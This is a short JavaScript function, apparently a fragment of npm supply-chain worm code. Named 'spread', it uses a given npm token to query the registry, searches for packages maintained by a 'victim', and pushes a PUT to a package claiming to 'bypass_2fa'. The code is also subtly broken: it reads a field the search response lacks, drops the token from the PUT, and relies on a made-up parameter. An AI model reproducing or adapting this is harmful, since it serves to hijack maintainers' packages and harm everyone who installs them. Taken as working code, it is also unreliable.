async function spread(token) {
  const res = await fetch("https://registry.npmjs.org/-/npm/v1/tokens", {
    headers: { Authorization: `Bearer ${token}` }
  });
  const search = await fetch("https://registry.npmjs.org/-/v1/search?text=maintainer:victim");
  const pkg = await search.json();
  await fetch(`https://registry.npmjs.org/${pkg.name}`, {
    method: "PUT",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ bypass_2fa: true })
  });
  return res;
}
